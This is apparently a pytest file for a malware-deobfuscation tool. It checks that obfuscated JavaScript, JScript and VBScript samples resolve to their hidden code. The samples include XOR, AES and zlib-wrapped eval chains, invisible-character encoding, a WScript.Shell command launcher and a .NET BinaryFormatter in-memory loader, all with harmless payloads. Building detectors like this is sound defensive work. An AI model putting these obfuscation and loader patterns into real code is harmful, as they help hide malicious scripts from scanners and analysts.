"""JavaScript written today is followed: what the language gained after 2017 (resolve/js_syntax.py, resolve/js_modern.py), the
variables an ``eval`` sees, events, and the .NET classes JScript creates by COM (resolve/net_com.py)."""

from __future__ import annotations

import base64
import hashlib
import sys
import zlib
from pathlib import Path

import pytest
from cryptography.hazmat.primitives import padding
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

from docutracex.resolve import js_eval, vbs_eval

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "scripts"))
import make_samples as ms  # noqa: E402

GOAL = "alert('FACTURA')"
D = "const d=s=>s.split('').map(c=>String.fromCharCode(c.charCodeAt(0)^1)).join('');"
P = '"' + "".join(chr(ord(c) ^ 1) for c in GOAL) + '"'
KEY, IV = b"k" * 32, b"n" * 12
SEALED = AESGCM(KEY).encrypt(IV, GOAL.encode(), None)


def cbc(key: bytes) -> str:
    p = padding.PKCS7(128).padder()
    e = Cipher(algorithms.AES(key), modes.CBC(bytes(16))).encryptor()
    return (e.update(p.update(GOAL.encode()) + p.finalize()) + e.finalize()).hex()


def runs(code: str) -> str:
    r = js_eval.resolve(code)
    return "\n".join([*(str(x.data) for x in r.stages), *(str(s["value"]) for s in r.steps)])


SYNTAX = {
    "catch with no name": f"try {{ JSON.parse('x') }} catch {{ eval(d({P})) }}",
    "async": f"(async()=>{{ const c=await Promise.resolve(d({P})); eval(c) }})()",
    "await at the top": f"const c=await Promise.resolve(d({P})); eval(c)",
    "for await": f"(async()=>{{ for await (const c of [d({P})]) eval(c) }})()",
    "private names": f"class A{{ #k=1; #d(s){{return s.split('').map(c=>String.fromCharCode(c.charCodeAt(0)^this.#k)).join('')}} go(s){{return this.#d(s)}} }} eval(new A().go({P}))",
    "static block": f"class A{{ static c; static {{ this.c=d({P}) }} }} eval(A.c)",
    "static accessor": f"class A{{ static get c(){{return d({P})}} }} class B extends A{{}} eval(B.c)",
    "super": f"class A{{constructor(s){{this.s=s}} run(){{eval(d(this.s))}}}} class B extends A{{constructor(){{super({P})}} run(){{super.run()}}}} new B().run()",
    "inherited constructor": f"class A{{constructor(s){{this.s=s}}}} class B extends A{{q=d(this.s)}} eval(new B({P}).q)",
    "setter": f"const o={{set c(v){{eval(d(v))}}}}; o.c={P}",
    "generator": f"function* g(){{ for(const ch of d({P})) yield ch }} eval([...g()].join(''))",
    "endless generator": f"function* g(){{ let i=0; const s=d({P}); while(true) yield s[i++] }} const it=g(); let o=''; for(let i=0;i<{len(GOAL)};i++) o+=it.next().value; eval(o)",
    "async generator": f"async function* g(){{ yield await d({P}) }} (async()=>{{for await(const c of g()) eval(c)}})()",
    "||=": f"let c; c ||= d({P}); eval(c)", "??=": f"let c=null; c ??= d({P}); eval(c)", "&&=": f"let c='a'; c &&= d({P}); eval(c)",
    "?.()": f"const o={{f:d}}; eval(o?.f?.({P}))", "null?.b.c": f"const o=null; o?.a.b.c(); eval(d({P}))",
    "BigInt": "const k=0x1n; eval([..." + P + "].map(c=>String.fromCharCode(Number(BigInt(c.charCodeAt(0))^k))).join(''))",
    "digits apart": "const k=0b0000_0001; eval([..." + P + "].map(c=>String.fromCharCode(c.charCodeAt(0)^k)).join(''))",
    "tag of a template": "const x=(s,...v)=>s.raw[0].split('').reverse().join('')+v[0]; eval(x`(trela${\"'FACTURA')\"}`)",
    "iterator": f"const o={{*[Symbol.iterator](){{yield d({P})}}}}; for(const c of o) eval(c)",
    "import()": f"import('vm').then(vm=>vm.runInThisContext(d({P})))",
    "import": f"import vm from 'node:vm'; vm.runInNewContext(d({P}))",
    "import { as }": f"import {{runInThisContext as r}} from 'vm'; r(d({P}))",
    "import(data:)": "await import('data:text/javascript;base64," + base64.b64encode(GOAL.encode()).decode() + "')",
    "vm.Script": f"const vm=require('vm'); new vm.Script(d({P})).runInThisContext()",
    "vm sandbox": f"require('vm').runInNewContext('eval(z)',{{z:d({P})}})",
    "module._compile": f"const M=require('module'); new M()._compile(d({P}),'x.js')",
    "worker": f"const {{Worker}}=require('worker_threads'); new Worker(d({P}),{{eval:true}})",
    "Reflect": f"Reflect.apply(eval,null,[d({P})])",
    "Proxy": f"const p=new Proxy({{}},{{get:(t,k)=>d({P})}}); eval(p.zz)",
    "Map": f"const m=new Map([['a',d({P})]]); eval(m.get('a'))",
    "flat, at": f"eval([[[d({P})]]].flat(Infinity).at(-1))",
    "matchAll": f"eval([...'{GOAL.encode().hex()}'.matchAll(/../g)].map(m=>String.fromCharCode(parseInt(m[0],16))).join(''))",
    "Promise.all": f"Promise.all([d({P})]).then(([c])=>eval(c))",
    "rejected": f"Promise.reject(d({P})).catch(c=>eval(c))",
    "characters that are not seen": "const s=v=>[...v].map(w=>(w=w.codePointAt(0),w>=0xFE00&&w<=0xFE0F?w-0xFE00:w>=0xE0100&&w<=0xE01EF?w-0xE0100+16:null))"
                                    ".filter(n=>n!==null); eval(Buffer.from(s(`"
                                    + "".join(chr(0xFE00 + b) if b < 16 else chr(0xE0100 + b - 16) for b in GOAL.encode()) + "`)).toString())",
}
CIPHERS = {
    "AES-GCM": f"const c=require('crypto'); const x=c.createDecipheriv('aes-256-gcm','{KEY.decode()}','{IV.decode()}'); x.setAuthTag(Buffer.from('{SEALED[-16:].hex()}','hex'));"
               f" eval(x.update('{SEALED[:-16].hex()}','hex','utf8')+x.final('utf8'))",
    "AES-GCM, tag never checked": f"const x=require('crypto').createDecipheriv('aes-256-gcm','{KEY.decode()}','{IV.decode()}'); eval(x.update('{SEALED[:-16].hex()}','hex','utf8')+x.final('utf8'))",
    "scrypt": "const c=require('crypto'); const x=c.createDecipheriv('aes-256-cbc',c.scryptSync('pw','salt',32),Buffer.alloc(16));"
              f" eval(x.update('{cbc(hashlib.scrypt(b'pw', salt=b'salt', n=16384, r=8, p=1, dklen=32))}','hex','utf8')+x.final('utf8'))",
    "PBKDF2": "const c=require('crypto'); const x=c.createDecipheriv('aes-256-cbc',c.pbkdf2Sync('pw','salt',1000,32,'sha512'),Buffer.alloc(16));"
              f" eval(x.update('{cbc(hashlib.pbkdf2_hmac('sha512', b'pw', b'salt', 1000, 32))}','hex','utf8')+x.final('utf8'))",
    "WebCrypto": f"(async()=>{{const t=new TextEncoder();const k=await crypto.subtle.importKey('raw',t.encode('{KEY.decode()}'),'AES-GCM',false,['decrypt']);"
                 f"const p=await crypto.subtle.decrypt({{name:'AES-GCM',iv:t.encode('{IV.decode()}')}},k,Uint8Array.from(atob('{base64.b64encode(SEALED).decode()}'),c=>c.charCodeAt(0)));"
                 "eval(new TextDecoder().decode(p))})()",
    "inflate": f"eval(require('zlib').inflateSync(Buffer.from('{base64.b64encode(zlib.compress(GOAL.encode())).decode()}','base64')).toString())",
}
SCOPE = {
    "a variable of the function": f"function f(){{var b=d({P}); eval('eval(b)')}} f()",
    "this": "String.prototype.r=function(){var o='';for(var i=0;i<this.length;i++){o=eval('var c=this.toString().substr(i,1);c;')+o}return o}; eval(\"" + GOAL[::-1] + "\".r())",
    "what it declares": f"var h=d({P}); function g(){{eval('var z=h');return z}} eval(g())",
    "var in a block": f"for(let i=0;i<1;i++){{var q=d({P})}} eval(q)",
    "var in a catch": "try{throw 'al'}catch(e){var w=eval(\"e+'ert(\\\\'FACTURA\\\\')'\");eval(w)}",
    "a method for every text": "eval('String.prototype.zz=function(){return this.replace(\"#\",\"\")}'); eval(\"" + GOAL.replace("(", "#(") + "\".zz())",
    "a method borrowed": "function f(){return Array.prototype.slice.call(arguments).join('')} eval(f(\"" + GOAL[:5] + "\",\"" + GOAL[5:] + "\"))",
    "with a COM object": "var c='cmd /c echo FACTURA'; with(WScript){with(CreateObject('WScript.Shell')){Run(c,0,false)}}",
}
EVENTS = {
    "onload": f"window.onload=function(){{eval(d({P}))}}", "onload alone": f"onload=()=>{{eval(d({P}))}}",
    "addEventListener": f"window.addEventListener('load',()=>{{eval(d({P}))}})", "document": f"document.addEventListener('DOMContentLoaded',()=>{{eval(d({P}))}})",
    "a library": f"$(document).ready(function(){{eval(d({P}))}})", "an element": f"document.getElementById('x').onclick=function(){{eval(d({P}))}}",
    "an extension": f"chrome.runtime.onMessage.addListener((m)=>{{eval(d({P}))}})",
    "the answer of a command": f"require('child_process').exec('ver',(e,o)=>{{eval(d({P}))}})",
}


@pytest.mark.parametrize("name", [*SYNTAX, *CIPHERS, *SCOPE, *EVENTS])
def test_followed_to_the_code_it_runs(name: str) -> None:
    code = {**SYNTAX, **CIPHERS, **SCOPE, **EVENTS}[name]
    assert "FACTURA" in runs(D + code)


def test_dotnet_by_com_also_from_vbscript() -> None:
    r = vbs_eval.resolve('Set m = CreateObject("System.IO.MemoryStream")\nSet e = CreateObject("System.Text.UTF8Encoding")\n'
                         'm.Write e.GetBytes_4("abcdef"), 1, 3\nCreateObject("WScript.Shell").Run "cmd /c echo " & e.GetString((m.ToArray()))\n')
    assert any("echo bcd" in s["value"] for s in r.steps)


def test_dotnet_by_com_program_in_memory() -> None:
    stub = b"MZ" + bytes(58) + (64).to_bytes(4, "little") + b"PE\0\0" + b"factura stub, not a program" * 4
    data = base64.b64encode(b"\0\1serialized" + stub).decode()
    r = js_eval.resolve(f"""var t = new ActiveXObject('System.Security.Cryptography.FromBase64Transform'), e = new ActiveXObject('System.Text.ASCIIEncoding');
var b = e.GetBytes_4('{data}'), m = new ActiveXObject('System.IO.MemoryStream');
m.Write(t.TransformFinalBlock(b, 0, e.GetByteCount_2('{data}')), 0, {12 + len(stub)});
m.Position = 0;
new ActiveXObject('System.Runtime.Serialization.Formatters.Binary.BinaryFormatter').Deserialize_2(m).DynamicInvoke([]).CreateInstance('Factura');""")
    assert [s.data for s in r.stages if s.kind == "load"] == [stub]


@pytest.mark.parametrize(("sample", "url", "how"), [
    ("js_modern_mjs", "https://cdn-update.example.net/factura/etapa3", "aes-gcm"),
    ("js_net_com_js", "https://billing-portal.example/f/2026-0187.txt", ".NET, by COM"),
])
def test_samples(sample: str, url: str, how: str) -> None:
    r = js_eval.resolve(getattr(ms, sample)().decode())
    assert not r.errors and url in [d["url"] for d in r.downloads] and any(how in str(s.recipe) for s in r.stages)


@pytest.mark.parametrize("code", [
    "document.querySelector('a').addEventListener('click', (e) => { e.target.go(e.x); });",
    "export default class Panel extends Base { #n = 0; get n() { return this.#n } sube() { return this.#n++ } }",
    "const r = await fetch('/api/estado'); console.log((await r.json())?.ok ?? 'nada');",
    "import x from 'https://cdn.example.org/lib.js'; x.start(Math.random().toString(36).slice(2));",
])
def test_ordinary_code_says_nothing(code: str) -> None:
    r = js_eval.resolve(code)
    assert not r.findings("javascript") and not [e for e in r.errors if "not parsed" in e]


def test_a_loop_that_waits_for_its_server_ends() -> None:
    r = js_eval.resolve("async function* p(){while(true){yield await fetch('https://cdn-update.example.net/t')}} (async()=>{for await(const c of p()) eval(c)})()")
    assert r.stats["seconds"] < 10


# --- limits: a script cannot take the memory or the time of the analysis ------------------------------------
@pytest.mark.parametrize("code", [
    "let a=3n; for(let i=0;i<64;i++) a=a*a;", "let a=2n; for(let i=0;i<64;i++) a=a**2n;", "let a=1n<<200000n; a=a*a;",
    "let a=1n<<9007199254740991n;", "let a=1n>>-9007199254740991n;", "let a=2n**9007199254740991n;",
])
def test_the_result_of_a_bigint_operation_has_a_limit(code: str) -> None:
    r = js_eval.resolve(code + "eval('never')")
    assert r.stats["seconds"] < 5 and "never" not in [str(s.data) for s in r.stages]


def test_bigint_operations_under_the_limit() -> None:
    from docutracex.resolve import js_modern as jm
    top = 1 << (jm.MAX_BITS - 1)
    assert jm.big_op("*", 1 << 1000, 1 << 1000) == 1 << 2000 and jm.big_op("<<", 0, 1 << 60) == 0 and jm.big_op("**", 1, 1 << 60) == 1
    for op, a, b in (("*", top, 4), ("<<", 1, jm.MAX_BITS), ("**", 2, jm.MAX_BITS), ("+", top << 2, 1)):
        with pytest.raises(js_eval.Limit):
            jm.big_op(op, a, b)
    # as BigInt.prototype code of the usual ciphers: 64-bit products that wrap
    assert "13816" in runs("eval(String(BigInt.asUintN(64, (0xffffffffffffffffn*0xffffffffffffffffn+13815n))))")


@pytest.mark.parametrize("fn", ["asUintN", "asIntN"])
@pytest.mark.parametrize("bits", ["9007199254740991", "1e12", "Infinity", "-1"])
def test_the_bits_of_asuintn_and_asintn_have_a_limit(fn: str, bits: str) -> None:
    r = js_eval.resolve(f"let a=BigInt.{fn}({bits},-5n); eval('never')")
    assert r.stats["seconds"] < 5 and not r.stages


@pytest.mark.parametrize("call", [
    "c.pbkdf2Sync('pw','s'+i,300000,32,'sha256')",
    "c.pbkdf2Sync('pw','s'+i,5000,4096,'sha1')",                 # few rounds, but a key of 205 pieces
    "c.scryptSync('pw','s'+i,32)",
    "(i%2?c.scryptSync('pw','s'+i,32):c.pbkdf2Sync('pw','s'+i,300000,32,'sha256'))",
])
def test_deriving_keys_has_one_budget_for_the_whole_script(call: str, monkeypatch: pytest.MonkeyPatch) -> None:
    from docutracex.resolve import js_modern as jm
    done: list[int] = []
    real_p, real_s = hashlib.pbkdf2_hmac, hashlib.scrypt

    def pbkdf2(name: str, pw: bytes, salt: bytes, rounds: int, size: int) -> bytes:
        done.append(rounds * -(-size // hashlib.new(name).digest_size))
        return real_p(name, pw, salt, 1, size)

    def scrypt(pw: bytes, *, salt: bytes, n: int, r: int, p: int, dklen: int, maxmem: int) -> bytes:
        done.append(2 * n * r * p)
        return real_s(pw, salt=salt, n=2, r=1, p=1, dklen=dklen)

    monkeypatch.setattr(jm.hashlib, "pbkdf2_hmac", pbkdf2)
    monkeypatch.setattr(jm.hashlib, "scrypt", scrypt)
    js_eval.resolve(f"const c=require('crypto'); let bad=0; for(let i=0;i<200;i++) {{ try {{ {call} }} catch(e) {{ bad++ }} }} eval('left '+bad)")
    assert 2 <= len(done) < 200 and jm.MAX_KDF // 2 < sum(done) <= jm.MAX_KDF
    done.clear()
    js_eval.resolve(f"const c=require('crypto'), i=0; {call}")   # the next script starts with its own
    assert len(done) == 1


def test_webcrypto_spends_the_same_budget() -> None:
    r = js_eval.resolve("""(async()=>{const k=await crypto.subtle.importKey('raw',new TextEncoder().encode('pw'),'PBKDF2',false,['deriveBits']);
let n=0; for(let i=0;i<50;i++){try{await crypto.subtle.deriveBits({name:'PBKDF2',salt:new Uint8Array(8),iterations:900000,hash:'SHA-256'},k,256);n++}catch(e){}} eval('done '+n)})()""")
    assert [str(s.data) for s in r.stages] == ["done 4"]
